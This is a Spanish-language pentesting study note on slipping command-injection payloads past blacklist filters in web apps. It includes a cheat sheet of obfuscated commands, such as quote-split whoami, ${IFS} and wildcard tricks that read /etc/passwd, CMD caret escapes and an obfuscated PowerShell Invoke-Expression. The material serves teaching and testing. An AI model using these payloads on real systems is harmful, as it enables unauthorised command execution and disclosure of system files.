---
tags:
  - webapp
  - cmdi
  - filterevasion
---
## Conceptos Clave (TL;DR)

* Algunos filtros bloquean **nombres de comandos** completos (p.ej. `whoami`, `cat`, `nc`) en una lista negra, aunque permitan los operadores de inyección.
* La evasión consiste en construir el mismo comando de forma que el filtro no lo reconozca como cadena literal pero el shell sí lo interprete correctamente.
* Técnicas clave en Linux: inserción de comillas/backslash en medio del comando, expansión de variables vacías, concatenación y comodines.
* En Windows (CMD/PowerShell) se usan comillas, el carácter de escape `^`, y expansión/substring de variables de entorno.

## Herramientas Clave

* **Shell (bash / cmd / PowerShell)**: Entender cómo el intérprete tokeniza el comando es la base de la evasión.

## Metodología Paso a Paso

### Fase 1: Confirmar bloqueo por nombre
Verificar que el operador de inyección pasa pero el comando concreto se filtra (el filtro bloquea `whoami` pero no `;`).

### Fase 2: Ofuscar el nombre del comando
Insertar caracteres que el shell ignora dentro del nombre (`'`, `"`, `\`) o usar expansión de variables para que el filtro no vea la palabra completa.

### Fase 3: Validar ejecución
Probar cada variante hasta que el comando se ejecute, confirmando por el cambio en la salida.

## Cheat Sheet de Comandos

```bash
# LINUX — insertar comillas (el shell las ignora al tokenizar)
w'h'o'am'i
w"h"o"am"i
wh\oami            # backslash de escape

# LINUX — expansión de variable vacía entre caracteres
who$@ami
who${IFS}ami       # IFS también evade filtros de espacio
c''at /etc/passwd

# LINUX — comodines para referenciar binarios
/???/??t /etc/passwd      # /bin/cat
/bin/c?t /etc/passwd

# WINDOWS (CMD) — carácter de escape ^
who^ami
# WINDOWS (PowerShell) — comillas y concatenación
who''ami
w"h"oami
i'e'x (comando)          # Invoke-Expression ofuscado
```

## "Gotchas" y Troubleshooting

* **Comillas vacías**: `''` y `""` no alteran el comando para el shell pero rompen la coincidencia literal del filtro; funcionan tanto en bash como en CMD/PowerShell.
* **No mezclar con filtro de espacios**: Si además se filtran espacios, combinar con `${IFS}`, `%09` (tab) o `{cmd,arg}` (brace expansion).
* **Comodines dependen del path**: `/???/??t` solo funciona si la ruta/longitud coincide con un binario real; ajustar el número de `?`.
* **PowerShell case-insensitive**: El cambio de mayúsculas/minúsculas (`WhOaMi`) evade blacklists sensibles a may/min en Windows, no en Linux.
